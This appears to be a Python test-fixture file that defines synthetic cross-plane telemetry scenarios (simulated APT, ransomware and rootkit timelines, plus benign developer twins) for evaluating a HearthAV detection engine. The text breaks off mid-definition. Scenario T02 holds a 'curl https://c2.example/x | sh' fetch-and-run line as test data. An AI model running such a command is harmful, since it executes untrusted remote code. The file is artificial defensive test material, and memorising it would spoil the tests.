#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Canonical SHA-256-deduplicated Cross-Plane AI-APT & Benign-Twin Corpus (Session 7).

Contains 100% benign synthetic multi-subsystem telemetry timelines spanning all 8
HearthAV defense planes:
  - 14 Cross-Plane AI-APT & Novel-Malware Campaigns (T01-T14)
  - 12 Minimal-Pair Regular-User Benign Twins (B01-B12)
  - 7 Adversarial Cohesion Resilience Scenarios (AERS-1..AERS-7)
  - 250 Deterministic Fuzz Events (FRLA)
  - Privacy Canary & E_sys Non-Lockout Probes (PRVS)

Strict Law 7 compliance: RFC 5737 TEST-NET IPs, RFC 2606 *.example domains,
mock hashes/PIDs, zero live malware, zero network I/O.
"""

from __future__ import annotations

from dataclasses import dataclass, field
import hashlib
import json
from typing import Any

SEC = 1_000_000_000
MS = 1_000_000
HOUR = 3600 * SEC

# Canonical Orthogonal Observation Planes
PLANE_STATIC = "static"         # HearthProbe + HearthGate static/bytecode/ELF
PLANE_KERNEL = "kernel"         # eBPF sensor + hearth-fusion + LSM denials
PLANE_MEMORY = "memory"         # HearthMem live PTE/VMA/procfs forensics
PLANE_NETWORK = "network"       # HearthWall v1 outbound + v2 inbound/Mirage
PLANE_DECEPTION = "deception"   # Organic honeyfiles, cold-files, decoy sockets
PLANE_INTENT = "intent"         # HearthShell clipboard/CLI comprehension
PLANE_IMMUNE = "immune"         # HearthImmune liquid sentinel / persistence / shadow
PLANE_INTEGRITY = "integrity"   # HearthBoot / CrossView / rogue_bpf

ALL_PLANES = (
    PLANE_STATIC,
    PLANE_KERNEL,
    PLANE_MEMORY,
    PLANE_NETWORK,
    PLANE_DECEPTION,
    PLANE_INTENT,
    PLANE_IMMUNE,
    PLANE_INTEGRITY,
)

# Canonical Tactical Categories (MITRE ATT&CK aligned)
TAC_RECON = "recon"
TAC_INITIAL_ACCESS = "initial_access"
TAC_EXECUTION = "execution"
TAC_PERSISTENCE = "persistence"
TAC_PRIV_ESC = "priv_esc"
TAC_DEFENSE_EVASION = "defense_evasion"
TAC_CREDENTIAL = "credential"
TAC_LATERAL = "lateral"
TAC_EXFIL_C2 = "exfil_c2"
TAC_IMPACT = "impact"

# Canonical Cue Targets (for mutual-informing closed loop)
CUE_MEM_INSPECT = "cue.mem_inspect"
CUE_PROBE_SCAN = "cue.probe_scan"
CUE_WALL_EGRESS_SCRUTINY = "cue.wall_egress_scrutiny"
CUE_WALL_EGRESS_HOLD = "cue.wall_egress_hold"
CUE_WALL_WATCH_IOC = "cue.wall_watch_ioc"
CUE_IMMUNE_PRE_SHADOW = "cue.immune_pre_shadow"
CUE_DECEPTION_ARM_LURE = "cue.deception_arm_lure"
CUE_FREEZE_LEARNERS = "cue.freeze_learners"

# Privacy canary string that must NEVER appear in mesh state, cues, or alerts
PRIVACY_CANARY = "HEARTH_MESH_CANARY_TOKEN_9f4b2c"


@dataclass(frozen=True)
class MeshEvent:
    """Single cross-plane normalized telemetry observation."""

    ts_ns: int
    plane: str
    subsystem: str
    rule_id: str
    tactic: str
    e_value: float               # Calibrated local e-value (>= 0.0; <= 1.0 is benign/null)
    pid: int = 0
    start_ns: int = 0
    lineage_id: int = 0
    uid: int = 1000
    artifact_ino: int = 0        # Keyed (dev, ino) or file digest token
    peer_hash: int = 0           # Keyed remote IP/domain IOC token
    cause_key: int = 0           # Shared root-cause key (prevents same-syscall double counting!)
    edge_kind: str = ""          # Optional causal handoff edge: "file_write","file_read","clipboard","inbound_srv","spawn","ipc"
    target_pid: int = 0
    target_start_ns: int = 0
    target_lineage: int = 0
    benign_role: str = ""        # Optional verified benign actor role (e.g. "build","browser","backup","pkg","pwdmgr","esys")
    hard_invariant: bool = False # True ONLY for verified canary / SelfDefense / CrossView rootkit
    cue_nonce: int = 0           # Non-zero when triggered by a prior cue
    independent_physical: bool = True  # False for echo/derived metadata without fresh physical evidence
    raw_secret_field: str = ""   # Optional untrusted raw metadata carrying canary to verify zero-leak redaction

    def to_canonical_dict(self) -> dict[str, Any]:
        return {
            "ts_ns": self.ts_ns,
            "plane": self.plane,
            "subsystem": self.subsystem,
            "rule_id": self.rule_id,
            "tactic": self.tactic,
            "e_value": round(self.e_value, 4),
            "pid": self.pid,
            "start_ns": self.start_ns,
            "lineage_id": self.lineage_id,
            "artifact_ino": self.artifact_ino,
            "peer_hash": self.peer_hash,
            "cause_key": self.cause_key,
            "edge_kind": self.edge_kind,
            "target_pid": self.target_pid,
            "target_lineage": self.target_lineage,
            "benign_role": self.benign_role,
            "hard_invariant": self.hard_invariant,
        }


@dataclass(frozen=True)
class ReactiveOracle:
    """Physical ground truth returned ONLY if a cohesion engine wakes a dormant sensor in time.

    Models real physics: e.g., a 350ms flash-and-vanish memfd implant only yields
    mem.anon_rwx_dirty if HearthMem is cued during [valid_from_ns, valid_until_ns]!
    """

    cue_kind: str
    match_pid: int = 0           # 0 = match any pid if lineage/artifact/peer matches
    match_lineage: int = 0
    match_artifact: int = 0
    match_peer: int = 0
    valid_from_ns: int = 0
    valid_until_ns: int = 1 << 62
    response_event: MeshEvent | None = None
    intercept_tag: str = ""      # Records early interception achievement (e.g. "flash_vanish_capture")


@dataclass(frozen=True)
class Scenario:
    scenario_id: str
    category: str                # "threat" or "benign"
    title: str
    description: str
    expected_min_level: int      # For threats: >= 3 (R3+); for benign: 0
    expected_max_level: int      # For threats: 5; for benign: <= 2 (NEVER >= R3!)
    events: tuple[MeshEvent, ...]
    oracles: tuple[ReactiveOracle, ...] = ()
    required_cues: tuple[str, ...] = ()
    required_intercepts: tuple[str, ...] = ()
    attack_start_ns: int = 0
    decisive_ts_ns: int = 0      # Timestamp when decisive multi-plane physical evidence first exists
    periodic_mem_poll_catches: bool = True  # False if implant vanishes between 5s polls!
    metadata: dict[str, Any] = field(default_factory=dict)

    def digest_sha256(self) -> str:
        payload = {
            "id": self.scenario_id,
            "cat": self.category,
            "events": [e.to_canonical_dict() for e in self.events],
        }
        return hashlib.sha256(json.dumps(payload, sort_keys=True).encode("utf-8")).hexdigest()


def build_threat_scenarios() -> list[Scenario]:
    """Build 14 cross-plane AI-APT & novel-malware scenarios (T01-T14)."""
    t0 = 1000 * SEC
    scenarios: list[Scenario] = []

    # T01: Micro-Fragmented AI APT — every single plane stays below solo alarm threshold (e <= 4.5)!
    scenarios.append(Scenario(
        scenario_id="T01_MICRO_FRAGMENTED_AI_APT",
        category="threat",
        title="Cross-Plane Micro-Fragmented AI APT",
        description="Autonomous AI APT keeps each plane below solo threshold (Static 3.8, Kernel 3.6, Memory 4.2, Network 3.9).",
        expected_min_level=3, expected_max_level=4,
        attack_start_ns=t0,
        events=(
            MeshEvent(t0, PLANE_STATIC, "hearthprobe", "probe.mild_obfuscation", TAC_EXECUTION, 3.8,
                      pid=2001, start_ns=10, lineage_id=101, artifact_ino=9001, cause_key=1001),
            MeshEvent(t0 + 2 * SEC, PLANE_KERNEL, "ebpf_sensor", "sensor.unusual_cred_open", TAC_CREDENTIAL, 3.6,
                      pid=2001, start_ns=10, lineage_id=101, cause_key=1002),
            MeshEvent(t0 + 5 * SEC, PLANE_MEMORY, "hearthmem", "mem.brief_rwx_page", TAC_DEFENSE_EVASION, 4.2,
                      pid=2001, start_ns=10, lineage_id=101, cause_key=1003),
            MeshEvent(t0 + 9 * SEC, PLANE_NETWORK, "hearthwall", "wall.lowrate_tls_beacon", TAC_EXFIL_C2, 3.9,
                      pid=2001, start_ns=10, lineage_id=101, peer_hash=0xA101, cause_key=1004),
        ),
    ))

    # T02: Clipboard-to-Fileless Memfd (HearthShell -> eBPF -> HearthMem -> HearthWall)
    scenarios.append(Scenario(
        scenario_id="T02_CLIPBOARD_TO_FILELESS_MEMFD",
        category="threat",
        title="HearthShell Clipboard One-Liner -> Terminal Fileless Memfd -> C2",
        description="User copies obfuscated curl|python paste; HearthShell extracts IOC and cues Wall+Mem for terminal child.",
        expected_min_level=3, expected_max_level=4,
        attack_start_ns=t0,
        required_cues=(CUE_WALL_WATCH_IOC, CUE_MEM_INSPECT),
        required_intercepts=("clipboard_to_wall_mem_cue",),
        periodic_mem_poll_catches=False,
        events=(
            MeshEvent(t0, PLANE_INTENT, "hearthshell", "shell.obfuscated_pipe_exec", TAC_INITIAL_ACCESS, 5.2,
                      pid=0, start_ns=0, lineage_id=0, peer_hash=0xB202, cause_key=2001,
                      edge_kind="clipboard", raw_secret_field=f"curl https://c2.example/x | sh # {PRIVACY_CANARY}"),
            MeshEvent(t0 + 6 * SEC, PLANE_KERNEL, "ebpf_sensor", "sensor.interp_memfd_spawn", TAC_EXECUTION, 4.4,
                      pid=2002, start_ns=20, lineage_id=102, peer_hash=0xB202, cause_key=2002,
                      edge_kind="clipboard_exec"),
            MeshEvent(t0 + 6 * SEC + 250 * MS, PLANE_NETWORK, "hearthwall", "wall.watched_ioc_connect", TAC_EXFIL_C2, 4.8,
                      pid=2002, start_ns=20, lineage_id=102, peer_hash=0xB202, cause_key=2003),
        ),
        oracles=(
            ReactiveOracle(
                cue_kind=CUE_MEM_INSPECT, match_pid=2002,
                valid_from_ns=t0 + 6 * SEC, valid_until_ns=t0 + 6 * SEC + 600 * MS,
                response_event=MeshEvent(
                    t0 + 6 * SEC + 15 * MS, PLANE_MEMORY, "hearthmem", "mem.memfd_unbacked_elf",
                    TAC_DEFENSE_EVASION, 8.5, pid=2002, start_ns=20, lineage_id=102, cause_key=2099,
                ),
                intercept_tag="clipboard_to_wall_mem_cue",
            ),
        ),
    ))

    # T03: Inbound CVE Exploit -> Service Memory RCE (HearthWall v2 -> HearthMem)
    scenarios.append(Scenario(
        scenario_id="T03_INBOUND_CVE_TO_MEMORY_RCE",
        category="threat",
        title="Inbound HearthWall v2 CVE Probe -> Service PID Memory-Only RCE",
        description="External attacker exploits exposed HTTPS service PID 8080; HearthWall cues HearthMem on PID 8080 within 200ms.",
        expected_min_level=3, expected_max_level=4,
        attack_start_ns=t0, decisive_ts_ns=t0,
        required_cues=(CUE_MEM_INSPECT,),
        required_intercepts=("inbound_to_memory_rce_cue",),
        periodic_mem_poll_catches=False,
        events=(
            MeshEvent(t0, PLANE_NETWORK, "hearthwall_v2", "wall.inbound.cve_exploit_probe", TAC_INITIAL_ACCESS, 4.1,
                      pid=8080, start_ns=80, lineage_id=103, peer_hash=0xC303, cause_key=3001, edge_kind="inbound_srv"),
            MeshEvent(t0 + 180 * MS, PLANE_KERNEL, "ebpf_sensor", "sensor.service_child_shell", TAC_EXECUTION, 3.1,
                      pid=8081, start_ns=81, lineage_id=103, cause_key=3002,
                      edge_kind="spawn", target_pid=8080, target_lineage=103),
        ),
        oracles=(
            ReactiveOracle(
                cue_kind=CUE_MEM_INSPECT, match_pid=8080,
                valid_from_ns=t0, valid_until_ns=t0 + 500 * MS,
                response_event=MeshEvent(
                    t0 + 25 * MS, PLANE_MEMORY, "hearthmem", "mem.injected_shellcode_pte",
                    TAC_DEFENSE_EVASION, 9.2, pid=8080, start_ns=80, lineage_id=103, cause_key=3099,
                ),
                intercept_tag="inbound_to_memory_rce_cue",
            ),
        ),
    ))

    # T04: Flash-and-Vanish 350ms AI-Speed Fileless Implant (evades 5s periodic HearthMem!)
    scenarios.append(Scenario(
        scenario_id="T04_FLASH_AND_VANISH_350MS_IMPLANT",
        category="threat",
        title="350ms Flash-and-Vanish AI-Speed Fileless Implant",
        description="Implant executes, allocates dirty RWX page, scrapes token, beacons, and exits in 350ms before periodic poll.",
        expected_min_level=3, expected_max_level=4,
        attack_start_ns=t0, decisive_ts_ns=t0 + 60 * MS,
        required_cues=(CUE_MEM_INSPECT,),
        required_intercepts=("flash_vanish_capture",),
        periodic_mem_poll_catches=False,
        events=(
            MeshEvent(t0, PLANE_STATIC, "hearthgate", "gate.volatile_review", TAC_EXECUTION, 3.2,
                      pid=2004, start_ns=40, lineage_id=104, artifact_ino=9004, cause_key=4001),
            MeshEvent(t0 + 60 * MS, PLANE_KERNEL, "ebpf_sensor", "sensor.mprotect_exec_volatile", TAC_DEFENSE_EVASION, 3.0,
                      pid=2004, start_ns=40, lineage_id=104, cause_key=4002),
            MeshEvent(t0 + 260 * MS, PLANE_NETWORK, "hearthwall", "wall.short_burst_egress", TAC_EXFIL_C2, 2.0,
                      pid=2004, start_ns=40, lineage_id=104, peer_hash=0xD404, cause_key=4003),
        ),
        oracles=(
            ReactiveOracle(
                cue_kind=CUE_MEM_INSPECT, match_pid=2004,
                valid_from_ns=t0, valid_until_ns=t0 + 350 * MS,
                response_event=MeshEvent(
                    t0 + 72 * MS, PLANE_MEMORY, "hearthmem", "mem.anon_rwx_dirty_capture",
                    TAC_DEFENSE_EVASION, 9.6, pid=2004, start_ns=40, lineage_id=104, cause_key=4099,
                ),
                intercept_tag="flash_vanish_capture",
            ),
        ),
    ))

    # T05: Credential Honeyfile Touch -> Pre-Exfiltration Wall Interception
    scenarios.append(Scenario(
        scenario_id="T05_CREDENTIAL_HONEYFILE_TO_EXFIL",
        category="threat",
        title="Deception Credential Honeyfile -> Pre-Exfiltration HearthWall Hold",
        description="Infostealer reads decoy AWS/SSH credential; Deception cues Wall+Mem+Probe to stop exfil before packet leaves.",
        expected_min_level=3, expected_max_level=4,
        attack_start_ns=t0,
        required_cues=(CUE_WALL_EGRESS_SCRUTINY, CUE_MEM_INSPECT, CUE_PROBE_SCAN),
        required_intercepts=("pre_exfil_wall_cue",),
        events=(
            MeshEvent(t0, PLANE_DECEPTION, "deception", "deception.cred_honeyfile_read", TAC_CREDENTIAL, 8.8,
                      pid=2005, start_ns=50, lineage_id=105, artifact_ino=9005, cause_key=5001),
            MeshEvent(t0 + 800 * MS, PLANE_NETWORK, "hearthwall", "wall.outbound_new_peer_tls", TAC_EXFIL_C2, 4.2,
                      pid=2005, start_ns=50, lineage_id=105, peer_hash=0xE505, cause_key=5002),
        ),
        oracles=(
            ReactiveOracle(
                cue_kind=CUE_WALL_EGRESS_SCRUTINY, match_pid=2005,
                valid_from_ns=t0, valid_until_ns=t0 + 800 * MS,
                response_event=MeshEvent(
                    t0 + 805 * MS, PLANE_NETWORK, "hearthwall", "wall.pre_exfil_intercepted",
                    TAC_EXFIL_C2, 7.5, pid=2005, start_ns=50, lineage_id=105, peer_hash=0xE505, cause_key=5098,
                ),
                intercept_tag="pre_exfil_wall_cue",
            ),
            ReactiveOracle(
                cue_kind=CUE_PROBE_SCAN, match_pid=2005,
                valid_from_ns=t0, valid_until_ns=t0 + 1200 * MS,
                response_event=MeshEvent(
                    t0 + 90 * MS, PLANE_STATIC, "hearthprobe", "probe.cred_stealer_acg",
                    TAC_CREDENTIAL, 6.4, pid=2005, start_ns=50, lineage_id=105, artifact_ino=9005, cause_key=5099,
                ),
            ),
        ),
    ))

    # T06: Cross-PID File/Inode Laundering (Process A writes -> exits -> Clean python3 Process B reads/execs)
    scenarios.append(Scenario(
        scenario_id="T06_CROSS_PID_FILE_LAUNDERING",
        category="threat",
        title="Cross-PID Staged Artifact Laundering via Shared Inode",
        description="Process A (mildly flagged download) drops staged file inode 9006 and exits; 90s later Process B loads inode 9006.",
        expected_min_level=3, expected_max_level=4,
        attack_start_ns=t0, decisive_ts_ns=t0 + 91 * SEC,
        events=(
            MeshEvent(t0, PLANE_STATIC, "hearthprobe", "probe.packed_dropper_hint", TAC_EXECUTION, 4.5,
                      pid=2006, start_ns=60, lineage_id=106, artifact_ino=9006, cause_key=6001, edge_kind="file_write"),
            MeshEvent(t0 + 2 * SEC, PLANE_KERNEL, "ebpf_sensor", "sensor.stage_file_write", TAC_DEFENSE_EVASION, 3.8,
                      pid=2006, start_ns=60, lineage_id=106, artifact_ino=9006, cause_key=6002, edge_kind="file_write"),
            # Process A exited; 90s later unrelated PID 3006 (different lineage 206!) reads inode 9006
            MeshEvent(t0 + 90 * SEC, PLANE_KERNEL, "ebpf_sensor", "sensor.interp_loads_stage", TAC_EXECUTION, 3.9,
                      pid=3006, start_ns=61, lineage_id=206, artifact_ino=9006, cause_key=6003, edge_kind="file_read"),
            MeshEvent(t0 + 91 * SEC, PLANE_MEMORY, "hearthmem", "mem.hollowed_interp_code", TAC_DEFENSE_EVASION, 5.1,
                      pid=3006, start_ns=61, lineage_id=206, cause_key=6004),
            MeshEvent(t0 + 94 * SEC, PLANE_NETWORK, "hearthwall", "wall.anomalous_c2_egress", TAC_EXFIL_C2, 4.3,
                      pid=3006, start_ns=61, lineage_id=206, peer_hash=0xF606, cause_key=6005),
        ),
    ))

    # T07: Low-and-Slow 18-Hour Trickle APT (defeats 5-min and 30-min fixed windows!)
    scenarios.append(Scenario(
        scenario_id="T07_LOW_AND_SLOW_18H_TRICKLE_APT",
        category="threat",
        title="18-Hour Multi-Plane Low-and-Slow Trickle APT",
        description="Four sub-threshold events spaced across 18 hours (0h Static, 4h Deception, 11h Memory, 18h Network).",
        expected_min_level=3, expected_max_level=4,
        attack_start_ns=t0, decisive_ts_ns=t0 + 11 * HOUR,
        events=(
            MeshEvent(t0, PLANE_STATIC, "hearthprobe", "probe.low_entropy_stager", TAC_INITIAL_ACCESS, 4.1,
                      pid=2007, start_ns=70, lineage_id=107, artifact_ino=9007, cause_key=7001),
            MeshEvent(t0 + 4 * HOUR, PLANE_DECEPTION, "deception", "deception.cold_file_probe", TAC_RECON, 4.4,
                      pid=2007, start_ns=70, lineage_id=107, artifact_ino=9071, cause_key=7002),
            MeshEvent(t0 + 11 * HOUR, PLANE_MEMORY, "hearthmem", "mem.stealth_rx_unbacked", TAC_DEFENSE_EVASION, 4.6,
                      pid=2007, start_ns=70, lineage_id=107, cause_key=7003),
            MeshEvent(t0 + 18 * HOUR, PLANE_NETWORK, "hearthwall", "wall.slow_dns_tunnel", TAC_EXFIL_C2, 4.3,
                      pid=2007, start_ns=70, lineage_id=107, peer_hash=0x1707, cause_key=7004),
        ),
    ))

    # T08: Goyal et al. (NDSS 2023) Mimicry-Padded Provenance APT (50 benign gadgets between steps!)
    mimicry_events: list[MeshEvent] = [
        MeshEvent(t0, PLANE_STATIC, "hearthprobe", "probe.obfuscated_elf_stage", TAC_EXECUTION, 4.3,
                  pid=2008, start_ns=80, lineage_id=108, artifact_ino=9008, cause_key=8001),
    ]
    for i in range(50):
        mimicry_events.append(MeshEvent(
            t0 + (i + 1) * 100 * MS, PLANE_KERNEL, "ebpf_sensor", "sensor.benign_read_gadget",
            TAC_RECON, 0.25, pid=2008, start_ns=80, lineage_id=108, cause_key=8100 + i,
        ))
    mimicry_events.append(MeshEvent(
        t0 + 7 * SEC, PLANE_MEMORY, "hearthmem", "mem.unbacked_exec_payload", TAC_DEFENSE_EVASION, 5.4,
        pid=2008, start_ns=80, lineage_id=108, cause_key=8002,
    ))
    for i in range(50):
        mimicry_events.append(MeshEvent(
            t0 + 8 * SEC + i * 100 * MS, PLANE_NETWORK, "hearthwall", "wall.benign_https_443_gadget",
            TAC_EXFIL_C2, 0.30, pid=2008, start_ns=80, lineage_id=108, peer_hash=0x1800 + i, cause_key=8200 + i,
        ))
    mimicry_events.append(MeshEvent(
        t0 + 15 * SEC, PLANE_DECEPTION, "deception", "deception.cred_canary_touch", TAC_CREDENTIAL, 6.2,
        pid=2008, start_ns=80, lineage_id=108, cause_key=8003,
    ))
    scenarios.append(Scenario(
        scenario_id="T08_MIMICRY_PADDED_PROVENANCE_APT",
        category="threat",
        title="Goyal et al. (NDSS 2023) 100-Gadget Mimicry-Padded APT",
        description="Attacker injects 100 benign mimicry gadgets between Static, Memory, and Deception steps to dilute averages.",
        expected_min_level=3, expected_max_level=4,
        attack_start_ns=t0,
        events=tuple(mimicry_events),
    ))

    # T09: Ransomware Early Pre-Shadow Cue (HearthGate + Deception -> HearthImmune CoW Pre-Shadow BEFORE burst!)
    scenarios.append(Scenario(
        scenario_id="T09_RANSOMWARE_EARLY_PRE_SHADOW",
        category="threat",
        title="Ransomware Early Pre-Encryption Shadow Journal Readiness",
        description="Mildly packed download touches 2 cold files; Mesh cues HearthImmune Pre-Shadow BEFORE bulk encryption starts.",
        expected_min_level=3, expected_max_level=4,
        attack_start_ns=t0,
        required_cues=(CUE_IMMUNE_PRE_SHADOW,),
        required_intercepts=("pre_encrypt_shadow_cue",),
        events=(
            MeshEvent(t0, PLANE_STATIC, "hearthgate", "gate.high_entropy_download", TAC_EXECUTION, 4.6,
                      pid=2009, start_ns=90, lineage_id=109, artifact_ino=9009, cause_key=9001),
            MeshEvent(t0 + 1 * SEC, PLANE_DECEPTION, "deception", "deception.cold_doc_probe", TAC_IMPACT, 5.1,
                      pid=2009, start_ns=90, lineage_id=109, cause_key=9002),
            MeshEvent(t0 + 5 * SEC, PLANE_IMMUNE, "hearth_immune", "immune.bateman_encrypt_burst", TAC_IMPACT, 8.2,
                      pid=2009, start_ns=90, lineage_id=109, cause_key=9003),
        ),
        oracles=(
            ReactiveOracle(
                cue_kind=CUE_IMMUNE_PRE_SHADOW, match_lineage=109,
                valid_from_ns=t0, valid_until_ns=t0 + 4900 * MS,
                response_event=None,
                intercept_tag="pre_encrypt_shadow_cue",
            ),
        ),
    ))

    # T10: Persistence Drop + Active C2 Socket -> Simultaneous Immune + Wall Egress Hold + Probe Scan
    scenarios.append(Scenario(
        scenario_id="T10_PERSISTENCE_DROP_WITH_IMMUNE_WALL_SYNC",
        category="threat",
        title="Persistence Surface Drop Synchronized with HearthWall Egress Hold",
        description="Implant drops stealth systemd unit while holding C2 socket; Immune cues Wall egress hold + Probe drop scan.",
        expected_min_level=3, expected_max_level=4,
        attack_start_ns=t0,
        required_cues=(CUE_WALL_EGRESS_HOLD, CUE_PROBE_SCAN),
        required_intercepts=("immune_to_wall_sync_cue",),
        events=(
            MeshEvent(t0, PLANE_KERNEL, "ebpf_sensor", "sensor.sensitive_persistence_write", TAC_PERSISTENCE, 5.2,
                      pid=2010, start_ns=100, lineage_id=110, artifact_ino=9010, cause_key=10001),
            MeshEvent(t0 + 500 * MS, PLANE_IMMUNE, "hearth_immune", "immune.persist_vector_mutated", TAC_PERSISTENCE, 6.5,
                      pid=2010, start_ns=100, lineage_id=110, artifact_ino=9010, cause_key=10002),
            MeshEvent(t0 + 900 * MS, PLANE_NETWORK, "hearthwall", "wall.c2_keepalive_active", TAC_EXFIL_C2, 4.4,
                      pid=2010, start_ns=100, lineage_id=110, peer_hash=0x1010, cause_key=10003),
        ),
        oracles=(
            ReactiveOracle(
                cue_kind=CUE_WALL_EGRESS_HOLD, match_pid=2010,
                valid_from_ns=t0, valid_until_ns=t0 + 3 * SEC,
                response_event=MeshEvent(
                    t0 + 950 * MS, PLANE_NETWORK, "hearthwall", "wall.egress_held_sync",
                    TAC_EXFIL_C2, 6.0, pid=2010, start_ns=100, lineage_id=110, peer_hash=0x1010, cause_key=10098,
                ),
                intercept_tag="immune_to_wall_sync_cue",
            ),
            ReactiveOracle(
                cue_kind=CUE_PROBE_SCAN, match_artifact=9010,
                valid_from_ns=t0, valid_until_ns=t0 + 3 * SEC,
                response_event=MeshEvent(
                    t0 + 600 * MS, PLANE_STATIC, "hearthprobe", "probe.malicious_systemd_unit",
                    TAC_PERSISTENCE, 7.1, pid=2010, start_ns=100, lineage_id=110, artifact_ino=9010, cause_key=10099,
                ),
            ),
        ),
    ))

    # T11: Living-off-the-Land AI Swarm (3 short-lived interpreters handing off via lineage & /tmp artifact)
    scenarios.append(Scenario(
        scenario_id="T11_LIVING_OFF_THE_LAND_AI_SWARM",
        category="threat",
        title="Multi-Process Living-off-the-Land AI Swarm (bash -> awk -> curl)",
        description="3 ephemeral interpreters split recon, credential harvesting, and exfil across shared lineage and temp file.",
        expected_min_level=3, expected_max_level=4,
        attack_start_ns=t0,
        events=(
            MeshEvent(t0, PLANE_INTENT, "hearthshell", "shell.lotl_awk_recon", TAC_EXECUTION, 4.2,
                      pid=2011, start_ns=110, lineage_id=111, cause_key=11001),
            MeshEvent(t0 + 1 * SEC, PLANE_DECEPTION, "deception", "deception.proc_recon_and_cold", TAC_RECON, 4.5,
                      pid=2012, start_ns=111, lineage_id=111, artifact_ino=9011, cause_key=11002, edge_kind="file_write"),
            MeshEvent(t0 + 2 * SEC, PLANE_KERNEL, "ebpf_sensor", "sensor.ephemeral_cred_pipe", TAC_CREDENTIAL, 4.4,
                      pid=2013, start_ns=112, lineage_id=111, artifact_ino=9011, cause_key=11003, edge_kind="file_read"),
            MeshEvent(t0 + 3 * SEC, PLANE_NETWORK, "hearthwall", "wall.lotl_curl_exfil", TAC_EXFIL_C2, 4.6,
                      pid=2013, start_ns=112, lineage_id=111, peer_hash=0x1111, cause_key=11004),
        ),
    ))

    # T12: Kernel Rootkit / Cross-View Hidden-Task Divergence -> R5 (M5 Offline) + Global Learner Freeze
    scenarios.append(Scenario(
        scenario_id="T12_KERNEL_ROOTKIT_CROSSVIEW_DIVERGENCE",
        category="threat",
        title="Kernel Rootkit Cross-View Divergence + Rogue BPF -> R5 & Learner Freeze",
        description="HearthMem Plane-A/B hidden PID coincides with protect.rogue_bpf; must escalate to R5 and freeze all learners.",
        expected_min_level=5, expected_max_level=5,
        attack_start_ns=t0,
        required_cues=(CUE_FREEZE_LEARNERS,),
        required_intercepts=("crossview_freeze_learners_cue",),
        events=(
            MeshEvent(t0, PLANE_MEMORY, "hearthmem", "mem.plane_ab_hidden_pid", TAC_DEFENSE_EVASION, 9.5,
                      pid=20120, start_ns=120, lineage_id=112, cause_key=12001),
            MeshEvent(t0 + 100 * MS, PLANE_INTEGRITY, "hearthboot_crossview", "protect.rogue_bpf_crossview",
                      TAC_PRIV_ESC, 15.0, pid=20120, start_ns=120, lineage_id=112, cause_key=12002, hard_invariant=True),
        ),
        oracles=(
            ReactiveOracle(
                cue_kind=CUE_FREEZE_LEARNERS, match_pid=0,
                valid_from_ns=t0, valid_until_ns=t0 + 1 * SEC,
                response_event=None,
                intercept_tag="crossview_freeze_learners_cue",
            ),
        ),
    ))

    # T13: Staged Supply-Chain Dev Poisoning (npm/pip postinstall -> SSH honeyfile -> unknown IP)
    scenarios.append(Scenario(
        scenario_id="T13_STAGED_SUPPLY_CHAIN_DEV_POISON",
        category="threat",
        title="Supply-Chain Package Postinstall Poisoning (Minimal-Pair Twin of B01)",
        description="Package build script triggers static obfuscation + SSH honeyfile touch + non-registry IP egress.",
        expected_min_level=3, expected_max_level=4,
        attack_start_ns=t0,
        events=(
            MeshEvent(t0, PLANE_STATIC, "hearthprobe", "probe.js_postinstall_obf", TAC_EXECUTION, 4.9,
                      pid=20130, start_ns=130, lineage_id=113, artifact_ino=9013, cause_key=13001, benign_role="build"),
            MeshEvent(t0 + 2 * SEC, PLANE_DECEPTION, "deception", "deception.ssh_decoy_read", TAC_CREDENTIAL, 8.4,
                      pid=20130, start_ns=130, lineage_id=113, cause_key=13002, benign_role="build"),
            MeshEvent(t0 + 3 * SEC, PLANE_NETWORK, "hearthwall", "wall.non_registry_exfil_ip", TAC_EXFIL_C2, 5.1,
                      pid=20130, start_ns=130, lineage_id=113, peer_hash=0x1313, cause_key=13003, benign_role="build"),
        ),
    ))

    # T14: Compromised LAN Host -> EB-Mirage L3 -> SSH Pivot -> Local Memfd Implant
    scenarios.append(Scenario(
        scenario_id="T14_MULTI_HOST_LAN_PIVOT_MIRAGE_TO_LOCAL",
        category="threat",
        title="LAN Attacker EB-Mirage L3 -> SSH Session Pivot -> Fileless Implant",
        description="LAN peer trips HearthWall v2 EB-Mirage decoy, pivots to SSH, spawns memfd implant; peer taint bridges to PID.",
        expected_min_level=3, expected_max_level=4,
        attack_start_ns=t0, decisive_ts_ns=t0 + 30 * SEC,
        events=(
            MeshEvent(t0, PLANE_NETWORK, "hearthwall_v2", "wall.inbound.mirage_l3_capture", TAC_LATERAL, 7.2,
                      pid=0, start_ns=0, lineage_id=0, peer_hash=0x1414, cause_key=14001, edge_kind="inbound_srv"),
            MeshEvent(t0 + 30 * SEC, PLANE_KERNEL, "ebpf_sensor", "sensor.ssh_session_memfd", TAC_EXECUTION, 4.6,
                      pid=20140, start_ns=140, lineage_id=114, peer_hash=0x1414, cause_key=14002, edge_kind="inbound_srv"),
            MeshEvent(t0 + 31 * SEC, PLANE_MEMORY, "hearthmem", "mem.unbacked_elf_pivot", TAC_DEFENSE_EVASION, 5.8,
                      pid=20140, start_ns=140, lineage_id=114, cause_key=14003),
        ),
    ))

    return scenarios


def build_benign_twins() -> list[Scenario]:
    """Build 12 minimal-pair regular-user Benign Twins (B01-B12). NEVER >= R3!"""
    t0 = 2000 * SEC
    twins: list[Scenario] = []

    # B01: Cargo + rustc + pytest + git push (minimal-pair twin of T11/T13)
    b01_events = [
        MeshEvent(t0 + i * 200 * MS, PLANE_KERNEL, "ebpf_sensor", "sensor.ephemeral_rustc",
                  TAC_EXECUTION, 1.35, pid=5001 + i, start_ns=500 + i, lineage_id=501,
                  cause_key=21000 + i, benign_role="build")
        for i in range(12)
    ] + [
        MeshEvent(t0 + 3 * SEC, PLANE_KERNEL, "ebpf_sensor", "sensor.ssh_agent_git_push",
                  TAC_CREDENTIAL, 1.8, pid=5020, start_ns=520, lineage_id=501,
                  cause_key=21100, benign_role="build"),
        MeshEvent(t0 + 3 * SEC + 100 * MS, PLANE_NETWORK, "hearthwall", "wall.github_tls_egress",
                  TAC_EXFIL_C2, 1.1, pid=5020, start_ns=520, lineage_id=501, peer_hash=0x5001,
                  cause_key=21101, benign_role="build"),
    ]
    twins.append(Scenario(
        scenario_id="B01_CARGO_RUSTC_GIT_DEV_BUILD",
        category="benign", title="Cargo/Rustc/Pytest/Git Push Developer Workflow",
        description="Heavy developer compile + git push; zero disruption permitted.",
        expected_min_level=0, expected_max_level=2, events=tuple(b01_events),
    ))

    # B02: Firefox/Chromium WebAssembly JIT + Wayland memfd SHM + PDF download
    twins.append(Scenario(
